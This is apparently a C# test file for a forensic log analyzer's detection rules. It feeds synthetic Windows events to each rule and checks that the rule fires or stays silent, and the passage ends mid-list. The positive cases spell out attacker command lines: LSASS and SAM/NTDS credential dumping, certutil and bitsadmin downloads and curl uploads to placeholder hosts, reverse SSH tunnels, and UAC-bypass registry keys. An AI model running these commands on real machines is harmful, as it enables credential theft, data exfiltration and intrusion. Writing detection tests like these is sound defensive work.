using System.Diagnostics;
using System.Text;
using System.Text.RegularExpressions;
using LogAnalyzer.Core.Services.Details;
using LogAnalyzer.Dfir.Detection;
using LogAnalyzer.Dfir.Model;
using Xunit;
using Xunit.Abstractions;

namespace LogAnalyzer.Dfir.Tests;

/// <summary>
/// The rules shipped with the application, run by the engine over events shaped as the parsers write them (source "EventLog:&lt;channel&gt;", EventData names).
/// Every event here is synthetic: a match shows that the rule reads the field it means to read, not that it was ever seen on a real incident.
/// Hosts and addresses are documentation placeholders.
/// </summary>
public sealed class ShippedRulePackTests(ITestOutputHelper output)
{
    private const string Security = "Security", Sysmon = "Microsoft-Windows-Sysmon/Operational", PowerShell = "Microsoft-Windows-PowerShell/Operational";
    private static readonly string Shipped = Path.Combine(AppContext.BaseDirectory, "Rules");
    private static readonly Lazy<DetectionEngine> Engine = new(() => DetectionEngine.Load(Shipped));

    /// <summary>Techniques a shipped rule names for which the application's ATT&amp;CK catalogue (ItemMeaning, LogAnalyzer.Core) has no entry yet.
    /// Only these exact ids are let through; remove the id once the catalogue describes it.</summary>
    private static readonly string[] NotYetInCatalogue = ["T1016.002"];

    // ------------------------------------------------------------------ events

    private static TimelineEvent Event(string channel, int id, params (string Name, string Value)[] fields) => new()
    {
        Time = Timestamp.Unknown(), Source = "EventLog:" + channel, EventId = id.ToString(), EvidenceId = "EV-1", Locator = "EventRecordID=1", Summary = "s", Host = "LAB-PC",
        Fields = fields.ToDictionary(x => x.Name, x => x.Value, StringComparer.OrdinalIgnoreCase),
    };

    private static string Full(string image) => image.Contains('\\') ? image : @"C:\Windows\System32\" + image;

    /// <summary>One process start as Security 4688 and as Sysmon 1 write it.</summary>
    private static TimelineEvent[] P(string image, string commandLine, string parent = "explorer.exe", string? original = null)
    {
        var name = Path.GetFileName(Full(image).Replace('\\', '/'));
        return
        [
            Event(Security, 4688, ("NewProcessName", Full(image)), ("CommandLine", commandLine), ("ParentProcessName", Full(parent)), ("SubjectUserName", "user")),
            Event(Sysmon, 1, ("Image", Full(image)), ("CommandLine", commandLine), ("ParentImage", Full(parent)), ("OriginalFileName", original ?? name), ("User", @"LAB-PC\user")),
        ];
    }

    private static TimelineEvent[] Ps(string script) => [Event(PowerShell, 4104, ("ScriptBlockText", script), ("ScriptBlockId", "1"))];
    private static TimelineEvent[] RegSet(string target) => [Event(Sysmon, 13, ("TargetObject", target), ("Image", Full("reg.exe")))];
    private static TimelineEvent[] FileMade(string target) => [Event(Sysmon, 11, ("TargetFilename", target), ("Image", Full("Taskmgr.exe")))];
    private static TimelineEvent[] DriverLoaded(string path) => [Event(Sysmon, 6, ("ImageLoaded", path))];
    private static TimelineEvent[] ServiceInstalled(string path) => [Event("System", 7045, ("ServiceName", "svc"), ("ImagePath", path))];
    private static TimelineEvent[] Defender(int id) => [Event("Microsoft-Windows-Windows Defender/Operational", id)];

    private sealed record Case(string File, TimelineEvent[][] Yes, TimelineEvent[][] No);
    private static Case C(string file, TimelineEvent[][] yes, TimelineEvent[][] no) => new(file + ".yml", yes, no);

    private const string Web = @"C:\Windows\System32\inetsrv\w3wp.exe", Sql = @"C:\Program Files\Microsoft SQL Server\MSSQL\Binn\sqlservr.exe";
    private const string Word = @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", Reader = @"C:\Program Files\Adobe\Acrobat DC\Acrobat\Acrobat.exe";
    // as Sysmon writes a per-user class key (the SID is a made-up placeholder)
    private const string Keys = @"HKU\S-1-5-21-0-0-0-1001_Classes\ms-settings\shell\open\command";

    private static readonly Case[] Cases =
    [
        C("win_defender_threat_detected", [Defender(1116), Defender(1117)], [Defender(1000), Defender(5007)]),
        C("win_system_service_installed_userpath", [ServiceInstalled(@"C:\Users\user\AppData\Local\Temp\x.sys")],
            [ServiceInstalled(@"C:\Windows\System32\drivers\x.sys"), ServiceInstalled(@"""C:\Program Files\Backup\agent.exe""")]),
        C("win_lsass_dump_comsvcs",
            [P("rundll32.exe", @"rundll32.exe C:\windows\system32\comsvcs.dll, MiniDump 624 C:\t\a.bin full"), P("rundll32.exe", @"""rundll32"" comsvcs,#24 624 a.bin full")],
            [P("rundll32.exe", @"rundll32.exe shell32.dll,Control_RunDLL"), P("tasklist.exe", "tasklist /m comsvcs.dll")]),
        C("win_lsass_dump_tool",
            [P(@"C:\Tools\procdump64.exe", "procdump64.exe -accepteula -ma lsass.exe out"), P(@"C:\Tools\pd.exe", "pd.exe /ma lsass out")],
            [P(@"C:\Tools\procdump.exe", "procdump.exe -ma -e w3wp.exe c:\\dumps"), P("findstr.exe", "findstr lsass report.txt")]),
        C("win_lsass_dump_file",
            [P("cmd.exe", @"cmd /c copy C:\Users\user\AppData\Local\Temp\lsass.DMP D:\x"), P("7z.exe", "7z a x.zip lsass_2.dmp"), FileMade(@"C:\Users\user\AppData\Local\Temp\lsass (2).DMP")],
            [P("cmd.exe", "cmd /c del memory.dmp"), P("notepad.exe", @"notepad C:\logs\lsass.log"), FileMade(@"C:\Windows\Minidump\010101-1.dmp"), FileMade(@"C:\logs\lsass.log")]),
        C("win_reg_save_sam_security",
            [P("reg.exe", @"reg save HKLM\SAM C:\t\s.hiv"), P("reg.exe", @"reg.exe  SAVE ""HKEY_LOCAL_MACHINE\SECURITY"" s /y")],
            [P("reg.exe", @"reg save HKLM\SOFTWARE C:\case\SOFTWARE /y"), P("reg.exe", @"reg query HKLM\SAM")]),
        C("win_reg_save_system",
            [P("reg.exe", @"C:\Windows\System32\reg.exe save HKLM\SYSTEM C:\case\SYSTEM /y")],
            [P("reg.exe", @"reg save HKLM\SYSTEM\CurrentControlSet\Services\x x.hiv"), P("reg.exe", @"reg query HKLM\SYSTEM /s")]),
        C("win_ntdsutil_ifm",
            [P("ntdsutil.exe", @"ntdsutil ""ac i ntds"" ifm ""create full c:\t"" q q")],
            [P("ntdsutil.exe", "ntdsutil snapshot list all"), P("cmd.exe", "cmd /c echo ifm create")]),
        C("win_shadow_copy_credential_files",
            [P("cmd.exe", @"cmd /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\ntds.dit c:\t"),
             P("cmd.exe", @"cmd /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy3\Windows\System32\config\SAM c:\t")],
            [P("cmd.exe", @"cmd /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Users\user\Documents\a.docx d:\"),
             P("cmd.exe", @"cmd /c dir C:\Windows\System32\config\SAM")]),
        C("win_stored_credential_listing",
            [P("cmdkey.exe", "cmdkey /list"), P("VaultCmd.exe", "vaultcmd -listcreds:x")],
            [P("cmdkey.exe", "cmdkey /add:server /user:u"), P("cmdkey.exe", "cmdkey /delete:server")]),
        C("win_gpp_cpassword_search",
            [P("findstr.exe", @"findstr /S /I cpassword \\example.invalid\sysvol\*.xml"), Ps(@"gci \\d\sysvol -r | sls cpassword")],
            [P("findstr.exe", "findstr /i error app.log"), P("notepad.exe", "notepad cpassword.txt"), Ps("# cpassword is not used here"), Ps("Get-ChildItem sysvol")]),
        C("win_findstr_password_files",
            [P("findstr.exe", @"findstr /si password *.xml *.ini *.txt")],
            [P("findstr.exe", @"findstr /i password app.config"), P("findstr.exe", @"findstr /s TODO *.cs *.xml")]),
        C("win_netsh_wlan_key_clear",
            [P("netsh.exe", @"netsh wlan show profile name=""Birou"" key=clear")],
            [P("netsh.exe", "netsh wlan show profiles"), P("netsh.exe", "netsh advfirewall show allprofiles")]),
        C("win_certutil_download",
            [P("certutil.exe", "certutil.exe -urlcache -split -f http://203.0.113.7/a.bin a.bin"), P("certutil.exe", "certutil /verifyctl /f https://example.invalid/a")],
            [P("certutil.exe", "certutil -urlcache * delete"), P("certutil.exe", @"certutil -addstore root C:\certs\ca.cer")]),
        C("win_certutil_decode",
            [P("certutil.exe", "certutil -decode a.txt a.exe"), P("certutil.exe", "certutil /decodehex a.hex a.bin")],
            [P("certutil.exe", "certutil -encode ca.cer ca.b64"), P("certutil.exe", "certutil -hashfile setup.msi SHA256")]),
        C("win_bitsadmin_transfer",
            [P("bitsadmin.exe", @"bitsadmin /transfer j /download /priority high http://203.0.113.7/a.bin C:\t\a.bin")],
            [P("bitsadmin.exe", "bitsadmin /list /allusers"), P("bitsadmin.exe", "bitsadmin /reset")]),
        C("win_bitsadmin_notify_command",
            [P("bitsadmin.exe", "bitsadmin /SetNotifyCmdLine j prog.exe NUL")],
            [P("bitsadmin.exe", "bitsadmin /getnotifyflags j"), P("bitsadmin.exe", "bitsadmin /info j /verbose")]),
        C("win_regsvr32_remote_scriptlet",
            [P("regsvr32.exe", "regsvr32 /s /n /u /i:http://203.0.113.7/a.sct scrobj.dll")],
            [P("regsvr32.exe", @"regsvr32 /s C:\Program Files\App\x.dll"), P("regsvr32.exe", "regsvr32 /i /n /s shell32.dll")]),
        C("win_mshta_url_or_inline",
            [P("mshta.exe", "mshta https://example.invalid/a.hta"), P("mshta.exe", "mshta vbscript:Close(1)")],
            [P("mshta.exe", @"""C:\Windows\System32\mshta.exe"" ""C:\Program Files\App\setup.hta"""), P("notepad.exe", "notepad http.txt")]),
        C("win_rundll32_inline_script",
            [P("rundll32.exe", @"rundll32.exe javascript:""\..\mshtml,RunHTMLApplication "";x")],
            [P("rundll32.exe", "rundll32.exe printui.dll,PrintUIEntry /in /n\\\\server\\p"), P("rundll32.exe", @"rundll32.exe C:\Windows\System32\shell32.dll,OpenAs_RunDLL a.js")]),
        C("win_msiexec_remote_package",
            [P("msiexec.exe", "msiexec /q /i https://example.invalid/a.msi")],
            [P("msiexec.exe", @"msiexec /i C:\Users\user\Downloads\app.msi /qn"), P("msiexec.exe", "msiexec /x {00000000-0000-0000-0000-000000000000} /qn"),
             P("msiexec.exe", "msiexec /i agent.msi SERVERURL=https://example.invalid /qn")]),
        C("win_installutil_user_folder",
            [P(@"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe", @"InstallUtil /logfile= /U C:\Users\user\AppData\Local\Temp\a.dll")],
            [P("InstallUtil.exe", @"InstallUtil.exe ""C:\Program Files\App\Service.exe"""), P("InstallUtil.exe", @"InstallUtil /LogFile=C:\Temp\i.log C:\App\Service.exe")]),
        C("win_regasm_regsvcs_user_folder",
            [P("RegAsm.exe", @"RegAsm.exe /U ""C:\Users\Public\my lib.dll"""), P("RegSvcs.exe", @"regsvcs C:\Users\user\AppData\Local\Temp\a.dll")],
            [P("RegAsm.exe", @"RegAsm.exe ""C:\Program Files\App\x.dll"" /codebase"), P("RegSvcs.exe", "regsvcs.exe /?")]),
        C("win_indirect_launcher",
            [P("forfiles.exe", @"forfiles /p C:\Windows /m notepad.exe /c ""powershell -c x"""), P("pcalua.exe", "pcalua.exe -a calc.exe")],
            [P("forfiles.exe", @"forfiles /p C:\logs /s /d -30 /c ""cmd /c del @path"""), P("pcalua.exe", "pcalua.exe")]),
        C("win_wmi_process_create",
            [P(@"C:\Windows\System32\wbem\WMIC.exe", "wmic process call create notepad.exe")],
            [P("WMIC.exe", "wmic process list brief"), P("WMIC.exe", "wmic /node:srv process call create x.exe")]),
        C("win_wmi_remote_process_create",
            [P("WMIC.exe", "wmic /node:203.0.113.7 /user:u process call create x.exe")],
            [P("WMIC.exe", "wmic /node:srv os get caption"), P("WMIC.exe", "wmic process call create notepad.exe")]),
        C("win_office_starts_script_host",
            [P("powershell.exe", "powershell -nop", Word), P("mshta.exe", "mshta x.hta", Reader)],
            [P("splwow64.exe", "splwow64.exe 12288", Word), P("powershell.exe", "powershell", "explorer.exe")]),
        C("win_office_starts_shell",
            [P("cmd.exe", "cmd /c whoami", Word)],
            [P("cmd.exe", "cmd /c dir", "explorer.exe"), P("msedge.exe", "msedge.exe https://example.invalid", Word)]),
        C("win_script_host_download_temp",
            [P("wscript.exe", @"wscript.exe ""C:\Users\user\Downloads\factura.js"""), P("cscript.exe", @"cscript //nologo C:\Users\user\AppData\Local\Temp\a.vbs")],
            [P("cscript.exe", @"cscript //nologo C:\Windows\System32\slmgr.vbs /dli"), P("wscript.exe", @"wscript C:\Scripts\logon.vbs")]),
        C("win_uac_shell_open_keys",
            [P("reg.exe", @"reg add HKCU\Software\Classes\ms-settings\shell\open\command /d x /f"), P("reg.exe", @"reg add HKCU\Software\Classes\mscfile\shell\open\command /ve"),
             RegSet(Keys + @"\DelegateExecute"), Ps(@"New-Item 'HKCU:\Software\Classes\ms-settings\Shell\Open\command' -Force")],
            [P("reg.exe", @"reg add HKCU\Software\Classes\txtfile\shell\open\command /ve"), P("control.exe", "control ms-settings:"),
             RegSet(@"HKU\S-1-5-21-0-0-0-1001_Classes\Applications\a.exe\shell\open\command\(Default)"), RegSet(@"HKLM\SOFTWARE\Classes\mscfile\DefaultIcon"),
             Ps("Start-Process ms-settings:display"), Ps(@"Get-Item 'HKCU:\Software\Classes\ms-settings\shell\open\command'"),
             P("reg.exe", @"reg query HKCU\Software\Classes\mscfile\shell\open\command"), RegSet(@"HKLM\SOFTWARE\Classes\mscfile\shell\open\command\(Default)")]),
        C("win_uac_autoelevated_child",
            [P("cmd.exe", "cmd.exe", "fodhelper.exe"), P("powershell.exe", "powershell", "eventvwr.exe")],
            [P("mmc.exe", @"mmc.exe eventvwr.msc", "eventvwr.exe"), P("cmd.exe", "cmd.exe", "explorer.exe")]),
        C("win_known_abused_driver",
            [ServiceInstalled(@"\??\C:\Program Files\Tool\RTCore64.sys"), DriverLoaded(@"C:\Windows\System32\drivers\gdrv.sys")],
            [ServiceInstalled(@"C:\Windows\System32\drivers\disk.sys"), ServiceInstalled(@"C:\Program Files\App\agent.exe"),
             DriverLoaded(@"C:\Windows\System32\drivers\ndis.sys"), DriverLoaded(@"C:\Windows\System32\drivers\mygdrv.sys")]),
        C("win_ssh_reverse_tunnel",
            [P(@"C:\Windows\System32\OpenSSH\ssh.exe", "ssh -N -R 4444:localhost:3389 user@example.invalid"), P(@"C:\t\plink.exe", "plink.exe -R 127.0.0.1:8080:10.0.0.1:80 u@example.invalid"),
             P("ssh.exe", "ssh -fNR 1080 u@example.invalid"), P("ssh.exe", "ssh -o RemoteForward=\"9000 localhost:22\" h")],
            [P("ssh.exe", "ssh user@example.invalid"), P("ssh.exe", "ssh -L 8080:localhost:80 -r x user@example.invalid"), P("scp.exe", "scp -r dir u@example.invalid:/tmp")]),
        C("win_tunnel_tools",
            [P(@"C:\t\ngrok.exe", "ngrok.exe tcp 3389"), P(@"C:\t\chisel.exe", "chisel.exe client 203.0.113.7:8000 R:socks"), P(@"C:\t\frpc.exe", "frpc.exe -c frpc.toml")],
            [P(@"C:\t\ngrok.exe", "ngrok.exe version"), P("notepad.exe", "notepad chisel-client.txt"), P("cmd.exe", "cmd /c del ngrok.log")]),
        C("win_tscon_session_takeover",
            [P("tscon.exe", "tscon 2 /dest:rdp-tcp#1")],
            [P("tscon.exe", "tscon /?"), P("query.exe", "query session")]),
        C("win_mstsc_shadow",
            [P("mstsc.exe", "mstsc /shadow:2 /control")],
            [P("mstsc.exe", "mstsc /v:server"), P("mstsc.exe", "mstsc /shadow:2 /noConsentPrompt")]),
        C("win_mstsc_shadow_no_consent",
            [P("mstsc.exe", "mstsc /v:srv /shadow:2 /noconsentprompt")],
            [P("mstsc.exe", "mstsc /shadow:2 /control"), P("mstsc.exe", "mstsc /v:server /admin")]),
        C("win_wmi_output_to_admin_share",
            [P("cmd.exe", @"cmd.exe /Q /c whoami 1> \\127.0.0.1\ADMIN$\__1700000000.1 2>&1", "WmiPrvSE.exe")],
            [P("cmd.exe", @"cmd /c dir \\127.0.0.1\ADMIN$\Temp"), P("cmd.exe", @"cmd /c echo x > \\server\ADMIN$\__a")]),
        C("win_webserver_starts_recon",
            [P("whoami.exe", "whoami /all", Web), P("powershell.exe", "powershell -c x", @"C:\Apache24\bin\httpd.exe"), P("cmd.exe", "cmd /c whoami", Web)],
            [P("csc.exe", "csc.exe /noconfig", Web), P("whoami.exe", "whoami", "cmd.exe"), P("cmd.exe", "cmd /c convert a.png b.jpg", Web),
             P("net.exe", @"net use \\server\share", Web), P("cmd.exe", @"cmd /c net use Z: \\server\share", Web),
             P("cmd.exe", @"cmd /c copy C:\inetpub\internet users\a.txt D:\", Web), P("cmd.exe", @"cmd /c type C:\logs\whoami\a.log", Web)]),
        C("win_webserver_starts_shell",
            [P("cmd.exe", "cmd /c convert a.png b.jpg", Web)],
            [P("cmd.exe", "cmd /c whoami", Web), P("cmd.exe", "cmd /c convert a.png b.jpg", "services.exe")]),
        C("win_sqlserver_starts_recon",
            [P("cmd.exe", "cmd /c ipconfig /all", Sql), P("powershell.exe", "powershell -c whoami", Sql), P("net.exe", "net user", Sql)],
            [P("cmd.exe", @"cmd /c del D:\backup\old.bak", Sql), P("powershell.exe", "powershell x", "services.exe"), P("powershell.exe", "powershell x", Sql)]),
        C("win_sqlserver_starts_shell",
            [P("cmd.exe", @"cmd /c del D:\backup\old.bak", Sql), P("powershell.exe", @"powershell -File C:\jobs\nightly.ps1", Sql)],
            [P("cmd.exe", "cmd /c ipconfig", Sql), P("cmd.exe", @"cmd /c del D:\backup\old.bak", "services.exe"), P("powershell.exe", "powershell -c whoami", Sql)]),
        C("win_archive_with_password",
            [P(@"C:\Program Files\WinRAR\Rar.exe", "rar a -hpSecret1 d.rar C:\\Docs"), P("7z.exe", "7z.exe a -pSecret1 -mhe d.7z C:\\Docs")],
            [P("7z.exe", "7z a backup.7z C:\\Docs"), P("7z.exe", "7z x -pSecret1 d.7z"), P("7z.exe", "7z a -t7z out.7z -Path")]),
        C("win_cloud_sync_tool_upload",
            [P(@"C:\t\rclone.exe", @"rclone copy D:\Docs remote:bucket/x"), P(@"C:\t\megaput.exe", "megaput a.zip")],
            [P(@"C:\t\rclone.exe", "rclone version"), P(@"C:\t\rclone.exe", @"rclone copy D:\a E:\b"), P("robocopy.exe", @"robocopy C:\a \\server\share /MIR")]),
        C("win_curl_upload",
            [P("curl.exe", "curl -T a.zip ftp://203.0.113.7/"), P("curl.exe", "curl -F \"file=@a.zip\" https://example.invalid/u"), P("curl.exe", "curl --data-binary @a.bin https://example.invalid")],
            [P("curl.exe", "curl -fsSL https://example.invalid/a -o a"), P("curl.exe", "curl -t TTYPE=vt100 telnet://h"), P("curl.exe", "curl -F name=ion https://example.invalid")]),
        C("ps_keylogger_apis",
            [Ps("Add-Type -MemberDefinition '[DllImport(\"user32.dll\")] public static extern short GetAsyncKeyState(int k);' -Name K")],
            [Ps("Add-Type -MemberDefinition '[DllImport(\"user32.dll\")] public static extern bool ShowWindow(int h,int c);' -Name W"), Ps("# GetAsyncKeyState is a Windows function")]),
        C("win_recovery_environment_off",
            [P("ReAgentc.exe", "reagentc /disable"), P("wbadmin.exe", "wbadmin delete backup -keepVersions:0")],
            [P("ReAgentc.exe", "reagentc /info"), P("wbadmin.exe", "wbadmin start backup -backupTarget:E:"), P("wbadmin.exe", "wbadmin get versions")]),
    ];

    private static List<string> Matched(TimelineEvent[] events) =>
        Engine.Value.Run(events, [], _ => []).Select(r => Engine.Value.Rules.First(x => x.RuleId == r.RuleId).Source).Select(s => Path.GetFileName(s)!).ToList();

    private static List<string> Ids(TimelineEvent e) => Engine.Value.Run([e], [], _ => []).Select(r => r.RuleId).ToList();

    private static IEnumerable<SigmaLite.SigmaRule> SigmaRules() => SigmaLite.LoadDirectory(Path.Combine(Shipped, "sigma")).Rules;

    public static TheoryData<string> CaseFiles()
    {
        var d = new TheoryData<string>();
        foreach (var c in Cases) d.Add(c.File);
        return d;
    }

    [Theory]
    [MemberData(nameof(CaseFiles))]
    public void Each_rule_file_matches_its_events_and_stays_silent_on_the_others(string file)
    {
        var c = Cases.Single(x => x.File == file);
        var rules = SigmaRules().Where(r => Path.GetFileName(r.Identity.Source) == file).ToList();
        Assert.NotEmpty(rules);
        for (int i = 0; i < c.Yes.Length; i++)
            foreach (var e in c.Yes[i])
            {
                var expected = rules.Where(r => "EventLog:" + r.Channel == e.Source && ExpectsEvent(r, e)).Select(r => r.Identity.RuleId).ToList();
                if (expected.Count == 0) continue;   // a process event of a source for which the topic has no document
                var got = Ids(e);
                Assert.True(expected.All(got.Contains), $"{file}: positive #{i} ({e.Source} {e.EventId}) not matched: {Describe(e)}");
            }
        var own = rules.Select(r => r.Identity.RuleId).ToHashSet();
        for (int i = 0; i < c.No.Length; i++)
            foreach (var e in c.No[i])
                Assert.False(Ids(e).Any(own.Contains), $"{file}: negative #{i} matched: {e.Source} {Describe(e)}");
    }

    private static string Describe(TimelineEvent e) => string.Join("; ", e.Fields.Select(f => f.Key + "=" + f.Value));

    /// <summary>The event id a document is for, read from its title suffix or, for the older rules, from its file.</summary>
    private static bool ExpectsEvent(SigmaLite.SigmaRule r, TimelineEvent e) =>
        Regex.Match(r.Title, @"\((?:Security|Sysmon|PowerShell|System) (\d+)\)$") is not { Success: true } m || m.Groups[1].Value == e.EventId;

    [Fact]
    public void Every_shipped_rule_has_a_match_two_silences_a_text_and_a_known_technique()
    {
        Assert.Empty(Engine.Value.LoadErrors);
        var rules = SigmaRules().ToList();
        Assert.Equal(rules.Count, rules.Select(r => r.Id).Distinct(StringComparer.OrdinalIgnoreCase).Count());
        Assert.Equal(Engine.Value.Rules.Count, Engine.Value.Rules.Select(r => r.RuleId).Distinct(StringComparer.OrdinalIgnoreCase).Count());

        foreach (var r in rules)
        {
            var file = Path.GetFileName(r.Identity.Source)!;
            var c = Cases.SingleOrDefault(x => x.File == file);
            Assert.True(c is not null, $"{file}: no test cases");
            bool Same(TimelineEvent e) => e.Source == "EventLog:" + r.Channel && ExpectsEvent(r, e);
            Assert.True(c!.Yes.SelectMany(x => x).Any(e => Same(e) && Ids(e).Contains(r.Identity.RuleId)), $"{r.Title}: no event matches it");
            Assert.True(c.No.SelectMany(x => x).Count(Same) >= 2, $"{r.Title}: fewer than two events of its log that must not match");
            Assert.False(string.IsNullOrWhiteSpace(r.Description), r.Title);
            Assert.False(string.IsNullOrWhiteSpace(r.OwnFalsePositives), r.Title);
            AssertRomanianTitle(r.Title);
            AssertTechniques(file, r.Tags.Where(t => t.StartsWith("attack.", StringComparison.Ordinal)).Select(t => t[7..].ToUpperInvariant()).ToList());
        }
        foreach (var r in Engine.Value.Rules.Where(x => x.Kind == DetectionKind.Yara))
        {
            AssertRomanianTitle(r.Title);
            AssertTechniques(Path.GetFileName(r.Source)!, [r.MitreTechniqueId]);
            Assert.True(r.RuleId.StartsWith("YARA:MSBuild", StringComparison.Ordinal) || Files.Any(f => "YARA:" + f.Rule == r.RuleId), $"{r.RuleId}: no test files");
        }
        foreach (var y in Directory.GetFiles(Path.Combine(Shipped, "yara"), "*.yar"))
            foreach (var rule in YaraLite.Parse(File.ReadAllText(y), y).Rules)
            {
                Assert.False(string.IsNullOrWhiteSpace(rule.Meta.GetValueOrDefault("about")), rule.Name);
                Assert.False(string.IsNullOrWhiteSpace(rule.Meta.GetValueOrDefault("falsepositives")), rule.Name);
            }
    }

    private static void AssertRomanianTitle(string title)
    {
        Assert.DoesNotMatch(@"(?i)\b(the|of|with|via|from|detected|suspicious|execution|download|upload|credential|attack|shell access)\b", title);
        Assert.DoesNotMatch(@"(?i)\batac", title);   // a title says what was seen; it does not accuse
    }

    private static void AssertTechniques(string file, List<string> ids)
    {
        Assert.NotEmpty(ids);
        foreach (var id in ids.Except(NotYetInCatalogue))
        {
            var text = ItemMeaning.Technique(id);
            Assert.False(text.Contains("nu are încă o descriere") || text.Contains("(o variantă a ei)"), $"{file}: {id} is not in the application's ATT&CK catalogue");
        }
    }

    [Fact]
    public void A_renamed_program_is_still_recognised_by_Sysmon_through_its_original_name()
    {
        foreach (var (file, line, original) in new[]
        {
            ("win_certutil_download.yml", "x.exe -urlcache -f http://203.0.113.7/a a", "CertUtil.exe"),
            ("win_reg_save_sam_security.yml", @"x.exe save HKLM\SAM s", "reg.exe"),
            ("win_ssh_reverse_tunnel.yml", "x.exe -R 9000:localhost:22 h", "Plink"),
            ("win_cloud_sync_tool_upload.yml", @"x.exe sync D:\a remote:b", "rclone.exe"),
        })
            Assert.Contains(file, Matched([P(@"C:\t\x.exe", line, "explorer.exe", original)[1]]));
    }

    [Fact]
    public void Without_a_command_line_in_4688_the_command_rules_are_silent()
    {
        var bare = Event(Security, 4688, ("NewProcessName", Full("certutil.exe")), ("ParentProcessName", Full("cmd.exe")));
        Assert.Empty(Ids(bare));
    }

    [Fact]
    public void No_rule_file_holds_a_whole_command_line_of_the_tests()
    {
        var texts = Directory.GetFiles(Shipped, "*", SearchOption.AllDirectories).Select(f => (Name: Path.GetFileName(f), Text: File.ReadAllText(f))).ToList();
        var lines = Cases.SelectMany(c => c.Yes).SelectMany(x => x).Select(e => e.Fields.GetValueOrDefault("CommandLine", e.Fields.GetValueOrDefault("ScriptBlockText", "")))
            .Where(l => l.Length >= 20).Distinct();
        foreach (var line in lines)
            foreach (var (name, text) in texts)
                Assert.False(text.Contains(line, StringComparison.OrdinalIgnoreCase), $"{name} contains the command line: {line}");
    }

    // ------------------------------------------------------------------ ordinary work

    /// <summary>Command lines of ordinary work. The third value names the rule that is allowed to match, with the reason; empty = nothing may match.</summary>
    private static readonly (string Parent, string Line, string Allowed, string Why)[] Ordinary =
    [
        // Windows servicing and installers
        ("services.exe", @"C:\Windows\servicing\TrustedInstaller.exe", "", ""),
        ("svchost.exe", @"C:\Windows\System32\wuauclt.exe /RunHandlerComServer", "", ""),
        ("svchost.exe", @"C:\Windows\System32\usoclient.exe StartScan", "", ""),
        ("TiWorker.exe", @"C:\Windows\System32\dism.exe /online /cleanup-image /startcomponentcleanup", "", ""),
        ("services.exe", @"C:\Windows\System32\msiexec.exe /V", "", ""),
        ("msiexec.exe", @"C:\Windows\syswow64\MsiExec.exe -Embedding 9A1B C", "", ""),
        ("explorer.exe", @"C:\Windows\System32\msiexec.exe /i C:\Users\user\Downloads\tool.msi", "", ""),
        ("setup.exe", @"C:\Windows\System32\msiexec.exe /qn /norestart /i ""C:\Users\user\AppData\Local\Temp\x\vc_runtime.msi""", "", ""),
        ("setup.exe", @"C:\Windows\System32\regsvr32.exe /s ""C:\Program Files\App\shellext.dll""", "", ""),
        ("setup.exe", @"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\RegAsm.exe ""C:\Program Files\App\addin.dll"" /codebase /silent", "", ""),
        ("setup.exe", @"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /LogToConsole=false ""C:\Program Files\App\svc.exe""", "", ""),
        ("setup.exe", @"C:\Windows\System32\cmd.exe /c del /q C:\Users\user\AppData\Local\Temp\setup.tmp", "", ""),
        ("setup.exe", @"C:\Windows\System32\cscript.exe //B //NoLogo C:\Users\user\AppData\Local\Temp\check.vbs", "win_script_host_download_temp.yml", "instalator care rulează un script din Temp"),
        ("setup.exe", @"C:\Windows\System32\rundll32.exe C:\Windows\Installer\MSI1.tmp,zzzzInvokeManagedCustomActionOutOfProc", "", ""),
        ("services.exe", @"""C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe"" /svc", "", ""),
        ("svchost.exe", @"C:\Windows\System32\rundll32.exe C:\Windows\System32\Windows.StateRepositoryClient.dll,StateRepositoryDoMaintenanceTasks", "", ""),
        ("svchost.exe", @"C:\Windows\System32\rundll32.exe /d acproxy.dll,PerformAutochkOperations", "", ""),
        ("pcasvc", @"C:\Windows\System32\pcaui.exe /g {x} /x {y}", "", ""),
        ("MsMpEng.exe", @"""C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MpCmdRun.exe"" -SignaturesUpdateService -ScheduleJob", "", ""),
        ("svchost.exe", @"C:\Windows\System32\certutil.exe -f -generateSSTFromWU roots.sst", "", ""),
        ("setup.exe", @"C:\Windows\System32\msiexec.exe /i ""C:\Kit\agent.msi"" SERVER=https://mgmt.example.invalid:8443 /qn", "", ""),
        // Office, browsers, readers, printing
        ("explorer.exe", @"""C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"" /n ""C:\Users\user\Documents\raport.docx""", "", ""),
        ("WINWORD.EXE", @"C:\Windows\splwow64.exe 12288", "", ""),
        ("WINWORD.EXE", @"""C:\Program Files\Microsoft Office\root\Office16\protocolhandler.exe"" ms-word:ofe", "", ""),
        ("OUTLOOK.EXE", @"""C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"" --single-argument https://example.invalid/", "", ""),
        ("explorer.exe", @"""C:\Program Files\Google\Chrome\Application\chrome.exe"" --type=renderer --lang=ro", "", ""),
        ("firefox.exe", @"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc -childID 2", "", ""),
        ("Acrobat.exe", @"""C:\Program Files\Adobe\Acrobat DC\Acrobat\AcroCEF\AcroCEF.exe"" --backgroundcolor=16514043", "", ""),
        ("spoolsv.exe", @"C:\Windows\System32\PrintIsolationHost.exe -Embedding", "", ""),
        ("explorer.exe", @"rundll32.exe printui.dll,PrintUIEntry /o /n ""Imprimanta""", "", ""),
        ("explorer.exe", @"C:\Windows\System32\control.exe printers", "", ""),
        // backup and maintenance
        ("svchost.exe", @"C:\Windows\System32\wbadmin.exe start backup -backupTarget:E: -include:C: -quiet", "", ""),
        ("taskeng.exe", @"C:\Windows\System32\robocopy.exe C:\Data \\server\backup /MIR /R:1", "", ""),
        ("taskeng.exe", @"C:\Windows\System32\forfiles.exe /p C:\Logs /d -30 /c ""cmd /c del @path""", "", ""),
        ("taskeng.exe", @"""C:\Program Files\7-Zip\7z.exe"" a D:\backup\logs.7z C:\Logs", "", ""),
        ("taskeng.exe", @"""C:\Program Files\7-Zip\7z.exe"" a -pParolaBackup D:\backup\docs.7z C:\Docs", "win_archive_with_password.yml", "backup protejat cu parolă: nu se poate deosebi de strângerea de date"),
